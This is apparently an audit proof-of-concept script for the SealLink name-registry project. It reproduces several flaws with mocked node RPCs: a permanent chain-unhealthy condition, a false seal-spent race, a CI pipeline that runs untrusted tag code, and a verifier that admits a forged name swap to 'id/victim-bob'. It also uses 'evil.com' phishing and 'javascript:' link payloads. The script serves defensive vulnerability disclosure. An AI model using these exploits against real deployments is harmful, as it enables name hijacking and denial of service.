#!/usr/bin/env python3
"""
PoC 09 (HIGH H-14, H-15; MEDIUM M-06, M-07, M-10; LOW L-01, L-03):
  - H-14 (`nc_rpc_adapter.py`): Permanent `CHAIN_UNHEALTHY` liveness brick on ANY `0x14`
    log at `seq >= 259` (`max_spend_hops=257` vs `max_log_chain_hops=4096`), AND
    `_find_spender_cold` mempool RBF replacement race producing false `absent_from_utxo=True`!
  - H-15 (CI/Deploy Supply Chain & `build_site.py`): `deploy-site.yml:94` runs tag
    `tools/speclint.py` before staged `build_site.py`, staged `build_site.py:55-63`
    dynamically `exec_module`s untrusted `<root>/tools/build_bundle.py`, `release.yml`
    tag-mutation TOCTOU, AND `deploy-site.yml:63` semver sort inversion (`v1.0.0-draft.18` > `v1.0.0`)!
  - M-06 (Tier-2 SPV): Continuation page (`expected_cursor != None`, `updates=[]`, `has_more=False`)
    never binds `name` or `registration` -> swaps `name` to `id/victim-bob` and returns `ADMIT`!
  - M-07 (`nc_rpc_adapter.py`): `_get_active_blockhash` swallows `RuntimeError` without
    `_hdr_rpc_failed=True` (drops confirmed tx with `node_reachable=True`), AND `_is_rpc_not_found`
    misclassifies `HTTP 404 Not Found` as RPC `-5`.
  - M-10 (`mutation_audit.py`): Quantitative AST blind spots (CBOR duplicate numeric key guard
    `seallink_ref.py:1393` & role allowlist `seallink_verifier.py:2961` skipped; 934 `If` BoolOps,
    199 boolean `Assign`s, 242 non-code tuple rejections skipped; `AssertionError` -> `semantic_fail`).
  - L-01 & L-03: `CHANGELOG.md:14` vs `schemas/name-value.schema.json:7` (`additionalProperties: true`),
    and `build_site.py` protocol-relative `[phish](//evil.com/path)` bypass.

Target: SealLink v1.0.0-draft.18 @ 4522c4baa63ca309034258e32f49db1fb4e2ef15
Exit 0 iff all exploits + negative controls reproduce cleanly.
"""
from __future__ import annotations

import ast
import copy
import json
import struct
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import build_refusal_matrix as rm
import build_site as bs
import mutation_audit as ma
import nc_rpc_adapter as nca
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_REG = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def attack_h14_and_m07_cold_observer_bugs() -> None:
    kp = rm._kp("h14-key")
    pol = {"kind": "key", "pk": kp["comp"]}
    spk = rm._spk_hex(pol)
    sig_hex = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"
    bh = {h: _h32(f"h14-blk-{h}") for h in range(1, 300)}
    bh[0] = GENESIS_REG

    # --- H-14A: 260-checkpoint healthy 0x14 log -> build_chain_view returns node_reachable=False (CHAIN_UNHEALTHY!) ---
    txs: dict[str, dict] = {}
    gen_tx = _h32("h14-gen-tx")
    txs[gen_tx] = {
        "txid": gen_tx, "version": 2, "blockhash": bh[10], "confirmations": 280,
        "vin": [], "vout": [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": spk}}, {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": spk}}],
    }
    prev_tid = gen_tx
    cp_txids: list[str] = []
    for seq in range(1, 261):
        tid = _h32(f"h14-cp-tx-{seq}")
        ca = _h32(f"h14-cp-ca-{seq}")
        f14 = sl.encode_opreturn(0x14, ca).hex()
        txs[tid] = {
            "txid": tid, "version": 2, "blockhash": bh[10 + (seq // 2)], "confirmations": 280 - (seq // 2),
            "vin": [{"txid": prev_tid, "vout": 1, "sequence": 0xFFFFFFFF, "scriptSig": {"hex": ""}, "txinwitness": [sig_hex, kp["comp"]]}],
            "vout": [
                {"n": 0, "value_sat": 0, "scriptPubKey": {"hex": f14}},
                {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": spk}},
            ],
        }
        cp_txids.append(tid)
        prev_tid = tid

    # Wire checkpoint payload referencing genesis_seal_outpoint + head txid
    def _rpc_log(method: str, *args):
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 290, "headers": 290, "bestblockhash": bh[290], "initialblockdownload": False, "mediantime": 1795220000}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": 290}}
        if method == "getblockhash":
            return bh[int(args[0])]
        if method == "getblockheader":
            h_f = [h for h, v_b in bh.items() if v_b == args[0]][0]
            return {"hash": args[0], "height": h_f, "time": 1795220000 + h_f * 600, "mediantime": 1795220000 + h_f * 600, "confirmations": 291 - h_f}
        if method == "getrawmempool":
            return []
        if method == "getrawtransaction":
            return txs[args[0]]
        if method == "gettxout":
            # Only the head checkpoint's vout 1 is unspent!
            if args[0] == cp_txids[-1] and args[1] == 1:
                return {"bestblock": bh[290], "confirmations": 150, "scriptPubKey": {"hex": spk}}
            return None
        if method == "gettxspendingprevout":
            return [{"txid": args[0][0]["txid"], "vout": args[0][0]["vout"]}]
        if method == "getblock":
            return {"hash": args[0], "height": 200, "time": 1795220000, "tx": []}
        raise RuntimeError(f"unexpected rpc: {method} {args}")

    def _peer(method: str, *args):
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 290, "headers": 290, "bestblockhash": bh[290], "initialblockdownload": False}
        if method == "getblockhash":
            return bh[int(args[0])]
        raise RuntimeError(method)

    # Control: seq=10 log (<= 257 hops) -> node_reachable=True!
    wire_ctrl = {"payload": {"type": "seallink-log-checkpoint/1", "genesis_seal_outpoint": {"txid": cp_txids[249], "vout": 1}, "prev_log_outpoint": {"txid": cp_txids[-2], "vout": 1}, "seq": 10, "terminal": False, "next_log_vout": 1}, "checkpoint_txid": cp_txids[-1]}
    obs_c = nca.ColdNamecoinObserver(_rpc_log, [("p", _peer)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_c = obs_c.build_chain_view(wire_objects=[wire_ctrl], extra_txids=[cp_txids[-1]])

    # EXPLOIT / BRICK: seq=260 log (> 257 hops) -> Step 4 hits hop 258, sets utxo_rpc_failed=True -> node_reachable=False!
    wire_260 = {"payload": {"type": "seallink-log-checkpoint/1", "genesis_seal_outpoint": {"txid": gen_tx, "vout": 1}, "prev_log_outpoint": {"txid": cp_txids[-2], "vout": 1}, "seq": 260, "terminal": False, "next_log_vout": 1}, "checkpoint_txid": cp_txids[-1]}
    obs_b = nca.ColdNamecoinObserver(_rpc_log, [("p", _peer)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_260 = obs_b.build_chain_view(wire_objects=[wire_260], extra_txids=[cp_txids[-1]])

    # --- H-14B: _find_spender_cold mempool RBF replacement race -> false absent_from_utxo=True (SEAL_SPENT!) ---
    seal_tx = _h32("h14b-seal")
    rbf_old = _h32("h14b-rbf-old")
    rbf_new = _h32("h14b-rbf-new")
    txs_rbf = {
        rbf_new: {"txid": rbf_new, "confirmations": 0, "vin": [{"txid": seal_tx, "vout": 0}], "vout": []},
    }
    def _rpc_rbf(method: str, *args):
        if method == "gettxout":
            return None  # spent in mempool by rbf_new!
        if method == "gettxspendingprevout":
            return [{"txid": seal_tx, "vout": 0, "spendingtxid": rbf_old}]  # rbf_old just replaced by rbf_new!
        if method == "getrawtransaction":
            if args[0] == rbf_old:
                raise RuntimeError("RPC error -5: No such mempool or blockchain transaction")
            return txs_rbf[args[0]]
        if method == "getrawmempool":
            return [rbf_new]
        if method == "getblockhash":
            return bh[int(args[0])]
        if method == "getblock":
            return {"hash": args[0], "height": 290, "time": 1795220000, "tx": []}
        raise RuntimeError(f"unexpected: {method} {args}")

    obs_rbf = nca.ColdNamecoinObserver(_rpc_rbf, [("p", _peer)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    sp_rbf, abs_rbf = obs_rbf._find_spender_cold(seal_tx, 0, 290, tip_height=290, mempool_txs={}, mempool_set=set())

    # --- M-07: _get_active_blockhash swallows RuntimeError without _hdr_rpc_failed=True + HTTP 404 misclassified as -5 ---
    target_tx = _h32("m07-valid-confirmed-tx")
    def _rpc_m07(method: str, *args):
        if method == "getrawtransaction" and args[0] == target_tx:
            return {"txid": target_tx, "blockhash": bh[250], "confirmations": 41, "vin": [], "vout": []}
        if method == "getblockheader" and args[0] == bh[250]:
            return {"hash": bh[250], "height": 250, "time": 1795220000, "confirmations": 41}
        if method == "getblockhash" and int(args[0]) == 250:
            raise RuntimeError("transient RPC socket timeout on getblockhash")
        return _rpc_log(method, *args)

    obs_m07 = nca.ColdNamecoinObserver(_rpc_m07, [("p", _peer)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_m07 = obs_m07.build_chain_view(extra_txids=[target_tx])
    http_404_as_not_found = nca._is_rpc_not_found(RuntimeError("HTTP 404 Not Found"))

    print("[H-14 & M-07 - ColdNamecoinObserver 0x14 Brick, Mempool RBF Race, & Silent RPC Swallowing]")
    print(f"  H-14A Control (seq=10 0x14 log):        node_reachable={cv_c['node_reachable']}")
    print(f"  H-14A BRICK   (seq=260 0x14 log):       node_reachable={cv_260['node_reachable']} (PERMANENT CHAIN_UNHEALTHY!)")
    print(f"  H-14B EXPLOIT (mempool RBF race):       spender={sp_rbf}, absent_from_utxo={abs_rbf} (FALSE SEAL_SPENT!)")
    print(f"  M-07A EXPLOIT (getblockhash timeout):   node_reachable={cv_m07['node_reachable']}, target_tx_present={target_tx in cv_m07['txs']} (SILENTLY DROPPED!)")
    print(f"  M-07B HTTP 404 misclassified as -5:     {http_404_as_not_found}")

    assert cv_c["node_reachable"] is True
    assert cv_260["node_reachable"] is False
    assert sp_rbf is None and abs_rbf is True
    assert cv_m07["node_reachable"] is True and target_tx not in cv_m07["txs"]
    assert http_404_as_not_found is True


def attack_h15_and_l01_l03_ci_deploy_site() -> None:
    deploy_yml = (ROOT / ".github" / "workflows" / "deploy-site.yml").read_text(encoding="utf-8")
    release_yml = (ROOT / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
    build_site_src = (ROOT / "tools" / "build_site.py").read_text(encoding="utf-8")
    changelog = (ROOT / "CHANGELOG.md").read_text(encoding="utf-8")
    nv_schema = json.loads((ROOT / "schemas" / "name-value.schema.json").read_text(encoding="utf-8"))

    # H-15A: deploy-site.yml executes tag's `tools/speclint.py` before staged `build_site.py`,
    # AND staged `build_site.py` dynamically loads `<root>/tools/build_bundle.py` from untrusted `--root`!
    idx_speclint = deploy_yml.find("python3 tools/speclint.py --require-jsonschema")
    idx_build_site = deploy_yml.find('python3 "${RUNNER_TEMP}/build_site.py"')
    assert idx_speclint != -1 and idx_build_site != -1 and idx_speclint < idx_build_site
    assert 'root / "tools" / "build_bundle.py"' in build_site_src and "exec_module" in build_site_src

    # H-15B: release.yml tag-mutation TOCTOU (`gh release create` lacks `--target`, `deploy_site` lacks `tag_commit`)
    pub_sec = release_yml.split("  publish:")[1].split("  deploy_site:")[0]
    cmd_sec = pub_sec.split("--notes")[0]
    dep_sec = release_yml.split("  deploy_site:")[1]
    assert "gh release create" in cmd_sec and "--target" not in cmd_sec
    assert "tag_commit" not in dep_sec

    # H-15C: Empirical Git semver sort inversion without `-c versionsort.suffix=-`!
    assert "git tag --list 'v*' --sort=-v:refname" in deploy_yml and "versionsort.suffix" not in deploy_yml
    with tempfile.TemporaryDirectory() as td:
        subprocess.run(["git", "init", "-q"], cwd=td, check=True)
        subprocess.run(["git", "config", "user.email", "t@e"], cwd=td, check=True)
        subprocess.run(["git", "config", "user.name", "t"], cwd=td, check=True)
        (Path(td) / "f").write_text("x", encoding="utf-8")
        subprocess.run(["git", "add", "f"], cwd=td, check=True)
        subprocess.run(["git", "commit", "--no-gpg-sign", "-q", "-m", "init"], cwd=td, check=True)
        subprocess.run(["git", "-c", "tag.gpgSign=false", "-c", "tag.forceSignAnnotated=false", "tag", "v1.0.0-draft.18"], cwd=td, check=True)
        subprocess.run(["git", "-c", "tag.gpgSign=false", "-c", "tag.forceSignAnnotated=false", "tag", "v1.0.0"], cwd=td, check=True)
        top_buggy = subprocess.check_output(["git", "tag", "--list", "v*", "--sort=-v:refname"], cwd=td, text=True).splitlines()[0]
        top_fixed = subprocess.check_output(["git", "-c", "versionsort.suffix=-", "tag", "--list", "v*", "--sort=-v:refname"], cwd=td, text=True).splitlines()[0]
    assert top_buggy == "v1.0.0-draft.18" and top_fixed == "v1.0.0"

    # L-01: CHANGELOG.md:14 claims D18-DEC-5 enforced additionalProperties: false on name-value.schema.json,
    # while schemas/name-value.schema.json:7 STILL has additionalProperties: true!
    assert '"additionalProperties": false` on `schemas/name-value.schema.json`' in changelog or 'Enforced `"additionalProperties": false` on `schemas/name-value.schema.json`' in changelog
    assert nv_schema["additionalProperties"] is True

    # L-03: build_site._render_inline protocol-relative external URL bypass
    rendered_rel = bs._render_inline("[phish](//evil.com/path)", {})
    rendered_js = bs._render_inline("[xss](javascript:alert(1))", {})
    assert '<a href="//evil.com/path">phish</a>' in rendered_rel and "noopener" not in rendered_rel
    assert "javascript:" not in rendered_js

    print("[H-15, L-01, L-03 - CI/Deploy Isolation Bypass, Tag Sort Inversion, CHANGELOG Contradiction, & Site Link Bypass]")
    print(f"  H-15A deploy-site.yml runs tag speclint.py (offset {idx_speclint}) BEFORE staged build_site.py (offset {idx_build_site}) + dynamic exec_module(build_bundle.py)")
    print(f"  H-15B release.yml publish lacks --target & deploy_site omits tag_commit")
    print(f"  H-15C Git tag sort without versionsort.suffix=-: top={top_buggy!r} (downgrades v1.0.0!), fixed={top_fixed!r}")
    print(f"  L-01  name-value.schema.json additionalProperties={nv_schema['additionalProperties']} vs CHANGELOG.md:14 claim")
    print(f"  L-03  _render_inline('//evil.com/path')={rendered_rel!r}")


def attack_m06_tier2_continuation_name_swap() -> None:
    """
    seallink_verifier.py:9759-9785 & schemas/profile-artifact.schema.json:98-110:
    NameHistoryCursor omits `name` and `registration`, so an untrusted SPV server serving an
    empty terminal continuation page (`updates=[]`, `has_more=False`) swaps `pp["name"]` to
    `"id/victim-bob"` and gets `ADMIT` with Alice's `final_owner_policy` bound to `id/victim-bob`!
    """
    tgt = sl.bits_to_target(0x207FFFFF)
    def mine(prev_le: bytes, merkle_b: bytes, ntime: int) -> tuple[bytes, str]:
        for nonce in range(100000):
            hdr = struct.pack("<I", (0x0001 << 16) | 4) + prev_le + merkle_b + struct.pack("<III", ntime, 0x207FFFFF, nonce)
            h_le = sl.dsha256(hdr)
            if int.from_bytes(h_le, "little") <= tgt:
                return hdr, h_le[::-1].hex()
        raise RuntimeError("mine failed")

    hdr0, bhash0 = mine(b"\x00" * 32, b"\x11" * 32, 1795220000)
    hdr1, bhash1 = mine(bytes.fromhex(bhash0)[::-1], b"\x22" * 32, 1795220600)
    hdr2, bhash2 = mine(bytes.fromhex(bhash1)[::-1], b"\x33" * 32, 1795221200)
    ckpt1 = {"block_hash": bhash1, "epoch_start_time": 1795220000, "height": 1, "nbits_hex": "207fffff", "recent_11_times": [1795220000, 1795220600]}
    ckpt2 = {"block_hash": bhash2, "epoch_start_time": 1795220000, "height": 2, "nbits_hex": "207fffff", "recent_11_times": [1795220000, 1795220600, 1795221200]}

    alice_pol = {"kind": "key", "pk": rm._kp("m06-alice")["comp"]}
    cursor_from_p1 = {
        "height": 1, "owner_policy": alice_pol, "registration_height": 1,
        "txid": _h32("m06-alice-fu"), "vout": 0,
    }
    # Continuation page swaps `name` to "id/victim-bob" and `registration` to a forged outpoint!
    swapped_p2 = {
        "cursor_height": 1, "cursor_owner_policy": alice_pol, "cursor_txid": cursor_from_p1["txid"], "cursor_vout": 0,
        "genesis": bhash0, "has_more": False,
        "headers": [{"header_hex": hdr1.hex(), "height": 1}, {"header_hex": hdr2.hex(), "height": 2}],
        "limit": 64, "name": "id/victim-bob", "network": "regtest",
        "next_header_checkpoint": ckpt2,
        "registration": {"txid": _h32("m06-FORGED-REG"), "vout": 99},
        "type": "seallink-tier2-name-history/1", "updates": [],
    }
    v_reg = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=bhash0, enabled_modules=sv.Tier1Verifier._VALID_MODULES)
    r_swap = v_reg.verify_tier2_name_history_page(swapped_p2, alice_pol, trusted_checkpoint=ckpt1, expected_cursor=cursor_from_p1)

    print("[M-06 - Tier-2 SPV Continuation Page Never Binds name or registration]")
    print(f"  EXPLOIT (swapped name='id/victim-bob', forged reg): verdict={r_swap.verdict}, returned_name={r_swap.details.get('name')}, pol_matches_alice={r_swap.details.get('final_owner_policy') == alice_pol}")

    assert r_swap.verdict == "ADMIT" and r_swap.details["name"] == "id/victim-bob" and r_swap.details["final_owner_policy"] == alice_pol


def attack_m10_mutation_audit_blind_spots() -> None:
    """
    tools/mutation_audit.py:107-157, 241, 274-293, 414, 560:
    Proves that `mutation_audit.py` silently skips:
      - `seallink_ref.py:1393` (`if k_int in seen_int_keys: return None` — CBOR duplicate numeric key guard!)
      - `seallink_verifier.py:2961` (`if role not in ...: return None` — role allowlist guard!)
      - Hundreds of `If` BoolOps & boolean `Assign`s (`is_batch_sib_linkage`, `recheck_consistent`)
      - Internal production `AssertionError` misclassified as `semantic_fail`!
    """
    ref_rr = ma.enumerate_sites(ROOT / "tools" / "seallink_ref.py", "refusal-return", target_key="ref")
    ver_rr = ma.enumerate_sites(ROOT / "tools" / "seallink_verifier.py", "refusal-return", target_key="verifier")
    ver_logic = ma.enumerate_sites(ROOT / "tools" / "seallink_verifier.py", "logic", target_key="verifier")
    ref_lines_rr = {s["line"] for s in ref_rr}
    ver_lines_rr = {s["line"] for s in ver_rr}
    ver_lines_logic = {s["line"] for s in ver_logic}

    # Verify exact security-critical lines are invisible to mutation_audit!
    assert 1393 not in ref_lines_rr, "Expected CBOR duplicate key return None (L1393) to be skipped!"
    assert 2961 not in ver_lines_rr, "Expected role allowlist return None (L2961) to be skipped!"
    assert not any(12810 <= ln <= 12818 for ln in ver_lines_logic), "Expected is_batch_sib_linkage (L12810-12818) to be skipped!"

    # Verify internal production AssertionError is misclassified as semantic_fail!
    class _FakeProc:
        returncode = 1
        stdout = ""
        stderr = "Traceback...\nAssertionError: internal invariant\n"
    cls_out, _ = ma._classify_outcome(_FakeProc())
    assert cls_out == "semantic_fail"

    print("[M-10 - mutation_audit.py Structural Blind Spots Behind 100.0% Bar]")
    print(f"  CBOR duplicate numeric key guard (ref:1393) in refusal-return:   {1393 in ref_lines_rr}")
    print(f"  Role allowlist guard (verifier:2961) in refusal-return:          {2961 in ver_lines_rr}")
    print(f"  is_batch_sib_linkage (verifier:12810) in logic mode:             {12810 in ver_lines_logic}")
    print(f"  Internal AssertionError classified by --strict-semantic as:      {cls_out!r}")


if __name__ == "__main__":
    attack_h14_and_m07_cold_observer_bugs()
    attack_h15_and_l01_l03_ci_deploy_site()
    attack_m06_tier2_continuation_name_swap()
    attack_m10_mutation_audit_blind_spots()
    print("POC_09_REPRODUCED_OK")
